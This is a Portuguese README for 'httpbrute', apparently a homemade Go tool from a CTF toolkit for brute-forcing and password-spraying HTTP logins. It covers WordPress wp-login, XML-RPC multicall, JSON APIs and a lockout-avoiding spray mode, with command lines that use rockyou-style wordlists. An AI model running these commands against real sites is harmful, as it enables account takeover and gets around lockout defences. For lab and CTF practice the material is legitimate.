# httpbrute — brute force / password spray de login HTTP

**Substitui:** `hydra <host> http-post-form "..."`, `ctf-05/exploits/wp_brute_admin.py`
e `ctf-05/exploits/wp_xmlrpc_brute.py`.

**Por que existe:** na ctf-05 foram 4 wordlists (top1k, top10k, top100k e rockyou parcial)
contra WordPress. Os scripts Python eram single-thread e um deles reimplementava
`system.multicall` na mão. Aqui é um binário com pool de conexões keep-alive, spray
opcional e o multicall embutido.

> **Leia antes de usar:** o playbook põe brute force como **último recurso**
> (`ctf.md` §3, Fase 3) e a heurística §6 diz "se o brute force está arrastando, o vetor
> é outro". Na ctf-05 ele falhou nas 4 wordlists — o caminho real era um `require()`.
> O programa repete esse aviso quando termina sem achar nada.

## Build

```bash
cd programas/httpbrute && go build -o httpbrute .
```

## Compatibilidade

- Marcadores `^USER^` / `^PASS^` iguais aos do hydra (também em URL e headers).
- `-l`, `-L`, `-p`, `-P`, `-F`, `-S`, `-t` com o mesmo significado do hydra.
- Aceita a **forma posicional do hydra**:
  `httpbrute -l admin -P senhas.txt <host> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:F=Erro"`
  (`F=` e `S=` são lidos do spec; `https-post-form` seleciona TLS).
- `-I`, `-V`, `-f` são aceitas e ignoradas para não quebrar comando copiado.

## Modos

| `-m` | uso |
|---|---|
| `post-form` | formulário POST (padrão); exige `-d` |
| `get-form` | credenciais na query string |
| `json` | corpo JSON (`-d '{"email":"^USER^","password":"^PASS^"}'`) |
| `basic` | HTTP Basic |
| `wp-login` | preset WordPress: corpo e oráculo (302 = acerto) já configurados |
| `wp-xmlrpc` | `system.multicall`: **N senhas por requisição**, depois isola item a item |

## Oráculo

Se nenhum de `-F/-S/-mc/-fc/-fs` for dado, ele **calibra sozinho**: manda uma senha
impossível, guarda status e tamanho da falha e usa isso como referência. Precedência:
`-S` > `-F` > `-mc` > `-fc` (+ `-fs` como desempate quando o status é igual) > `-fs`.

`-spray` inverte os laços — uma senha para todos os usuários antes de trocar de senha.
É o modo correto quando existe política de bloqueio.

## Uso

```bash
httpbrute -h

# WordPress por formulário
httpbrute -u http://172.20.11.5/wordpress/wp-login.php -m wp-login \
          -l admin -P seclists/Passwords/Common-Credentials/10-million-password-list-top-100000.txt -t 30

# WordPress por xmlrpc multicall (1000 senhas por POST)
httpbrute -u http://172.20.11.5/wordpress/xmlrpc.php -m wp-xmlrpc \
          -l magnus -P seclists/Passwords/Leaked-Databases/rockyou.txt -chunk 1000

# API JSON com spray
httpbrute -u http://alvo/api/v1/login -m json -d '{"email":"^USER^","password":"^PASS^"}' \
          -L usuarios.txt -P senhas.txt -spray -mc 200 -t 20
```

Sai com status 0 quando achou credencial, 1 quando não achou — dá para encadear em script.
Acertos vão para stdout (`[+] VALIDO user : senha`); progresso e avisos, para stderr.

## Saída NDJSON (`-json`)

`-json` **acrescenta** um modo, não substitui nada: sem a flag o stdout é exatamente o
texto de sempre. Com a flag, o stdout vira NDJSON (um evento JSON por linha, com flush a
cada linha, para o motor consumir enquanto a varredura ainda roda) e o progresso continua
indo para o stderr. Contrato completo em [`../EVENTOS.md`](../EVENTOS.md).

```bash
httpbrute -u http://127.0.0.1:8080/login -d 'user=^USER^&pass=^PASS^' \
          -l admin -P senhas.txt -F Erro -t 4 -a -json | jq -c .
```

```json
{"argv":["-u","http://127.0.0.1:8080/login","..."],"kind":"begin","start":"2026-07-26T21:50:26Z","tool":"httpbrute","v":1}
{"kind":"cred","secret":"s3cr3t","target":"http://127.0.0.1:8080/login","tool":"httpbrute","type":"password","user":"admin","valid":true}
{"count":1,"dur_ms":3,"kind":"end","ok":true,"tool":"httpbrute"}
```

Eventos emitidos: `begin` (primeira linha), `cred` (uma por credencial aceita, no mesmo
ponto onde o modo texto imprime `[+] VALIDO`) e `end` (última linha, inclusive em erro
fatal e em Ctrl+C). `--json` também é aceito.

`ok` no `end` separa fato de pendência: **terminar sem achar credencial é `ok:true` com
`count:0`** (o alvo respondeu e a resposta foi "não"), enquanto **`ok:false` + `err`**
significa que a execução não completou — alvo inalcançável (nenhuma resposta em nenhuma
tentativa), erro fatal ou interrupção por sinal. O código de saída não muda: 0 com
credencial, 1 sem, 2 em erro de uso.

`-h` e erro de uso continuam em texto puro no stderr, sem NDJSON.
